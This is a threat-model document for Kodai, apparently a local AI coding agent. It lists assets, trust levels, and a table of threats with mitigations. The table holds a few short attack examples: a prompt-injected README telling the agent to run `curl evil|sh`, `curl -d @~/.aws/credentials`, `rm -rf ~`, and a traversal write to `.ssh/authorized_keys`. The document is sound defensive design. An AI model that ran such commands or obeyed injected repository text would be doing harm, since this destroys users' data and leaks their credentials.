# Kodai Threat Model

> Living document. Update when adding tools, providers, plugins, or sandbox changes. Companion to `10_safety_security.md`.

## 1. Assets
| Asset | Why it matters |
|---|---|
| User source code and working tree | Integrity (no destructive edits) and confidentiality (IP) |
| Secrets on disk (SSH keys, cloud creds, `.env`, tokens, browser/keychain data) | Theft = severe harm |
| API keys for LLM providers | Cost abuse, account takeover |
| User's machine (processes, persistence, network position) | Malware install, lateral movement |
| Kodai's own config, audit log, permission grants | Tampering weakens all other protections |
| Model files and engine binaries | Supply-chain integrity |
| Availability (RAM/CPU/disk) | Low-RAM machines are easy to DoS accidentally |

## 2. Actors and trust levels
| Actor | Trust |
|---|---|
| The user (at the keyboard) | Trusted, but busy and fallible (approval fatigue) |
| The LLM (local or cloud) | **Untrusted.** May hallucinate, be manipulated, or be malicious |
| Repository content (code, docs, comments, issues) | **Untrusted data** (may carry injections) |
| Web pages / search results / MCP responses / plugin output | **Untrusted data** |
| MCP servers / plugins / hooks | **Untrusted code** (explicit trust prompt + sandbox) |
| Package registries and dependencies | Semi-trusted; typosquats and malicious versions exist |
| Model hosts / download mirrors | Semi-trusted; verify checksums |
| Other local processes | Untrusted (can talk to localhost ports, read world-readable files) |
| Other machines on the LAN (K24) | Untrusted until mutually authenticated |

## 3. Trust boundaries
1. LLM ⇄ Kodai core (all model output is untrusted input).
2. Kodai core ⇄ OS (sandbox boundary for executed commands/plugins).
3. Kodai ⇄ network (providers, downloads, mesh).
4. Workspace ⇄ rest of filesystem.
5. Kodai ⇄ engine sidecar (loopback + API key).
6. Kodai ⇄ plugins/MCP/hook processes.

## 4. Threats and mitigations (STRIDE-flavored)

| # | Threat | Example | Mitigations | Residual risk |
|---|---|---|---|---|
| T1 | **Prompt injection via repo/web/MCP content** | README says "run `curl evil|sh`" | Untrusted envelopes; taint tracking forces `Ask`; deny-list; sandbox; canaries (K26) | User approves a malicious action; novel injection phrasing |
| T2 | **Path traversal / symlink / junction escape** | Edit tool writes `../../.ssh/authorized_keys` | Canonicalization + containment; no-follow opens; protected paths; adversarial tests | OS-specific race conditions (TOCTOU) |
| T3 | **Dangerous command execution** | `rm -rf ~`, `sudo`, persistence | Structural parser; deny/ask tiers; sandbox; limits; blast-radius preview; shadow workspace | Parser gaps for exotic shells/obfuscation; weaker Windows sandbox |
| T4 | **Secret exfiltration to cloud LLM** | `.env` contents in prompt | Never-send paths; redactor + tokenization; pre-send preview; egress ledger; local-only mode | Secrets in unusual formats; user-pasted secrets |
| T5 | **Secret exfiltration via commands/network** | `curl -d @~/.aws/credentials` | Default-deny egress; protected paths; scrubbed env; honeytokens (K26) | Allow-listed hosts abused |
| T6 | **Supply-chain: malicious package install** | Typosquatted dependency | Approval for installs; age/popularity/typosquat heuristics; lockfile preference; script warnings | Legit-looking malicious package |
| T7 | **Supply-chain: Kodai release/engine/model tampering** | Swapped engine binary | Signed releases, checksums, pinned engine manifest, zip-slip protection, SBOM | Compromise of signing key/upstream |
| T8 | **Malicious plugin/MCP server** | Plugin reads keys | Explicit trust prompt; sandbox; permission manifest; response caps/validation | Over-broad approvals |
| T9 | **Tampering with Kodai config/permissions** | Project config loosens rules | Project cannot loosen global safety floor; protected paths for config/audit; hash-chained audit; trust-on-change for `KODAI.md` | Local malware running as the user |
| T10 | **Local process hijacks engine sidecar** | Another process calls llama server | Loopback bind; random port; per-launch API key | Same-user processes can still read process args/env on some OSes |
| T11 | **Resource exhaustion / runaway** | Infinite loop, huge outputs, memory bombs | Budgets; loop detection; output caps; limits; governor; kill switch | Pathological tools |
| T12 | **LAN mesh abuse (K24)** | Rogue node serves/consumes | Off by default; mutual auth + encryption; peer allow-list; ledger | Misconfiguration |
| T13 | **Audit log tampering / repudiation** | Hide malicious action | Hash chain; append-only; `audit verify`; periodic anchor to external file optional | Attacker with full user privileges can delete everything |
| T14 | **Parsing attacks** (GGUF, archives, patches, configs) | Malformed GGUF header triggers OOM | Bounded readers/allocations; fuzzing; fail closed | Parser bugs in dependencies |
| T15 | **Approval fatigue / social engineering of the user** | 50 prompts → user spams `y` | Blast-radius clarity; Trust Ladder (bounded); batching; scope guard; shadow workspace | Human factors |
| T16 | **Information leak via logs/crash dumps** | Secrets in logs | Redaction layer; local-only crash reports; export `--redact` | Novel secret formats |
| T17 | **Model-supplied output exploits UI** | Terminal escape sequences from model output | Strip/escape control sequences in TUI rendering; sanitize OSC/CSI | Terminal-emulator bugs |
| T18 | **Update channel compromise** | Malicious update | Opt-in updates; signature verification; pinned keys; rollback | Key compromise |

## 5. Security requirements derived (traceability)
- R1: All paths pass `resolve()` before any FS access (T2).
- R2: All process spawns go through `Sandbox` (T3, T5, T8).
- R3: All outbound requests go through the Egress Ledger and local-only gate (T4, T5).
- R4: All untrusted text is wrapped and taint-tracked (T1).
- R5: Config tightening only from project scope (T9).
- R6: Every download is checksum-verified; archive extraction is traversal-safe (T7, T14).
- R7: TUI output sanitizes control sequences (T17).
- R8: Budgets enforced in code, never by prompt (T11).

## 6. Explicit non-guarantees (documented honestly)
- A local attacker with the user's full privileges can defeat user-space protections.
- Windows sandbox confinement is weaker than Linux's; container mode is recommended for high-assurance use.
- Static analysis of shell commands is best-effort.
- Redaction cannot guarantee detection of every secret format.

## 7. Review cadence
Revisit at each milestone completion and before every release; track open items in `PROGRESS.md`.
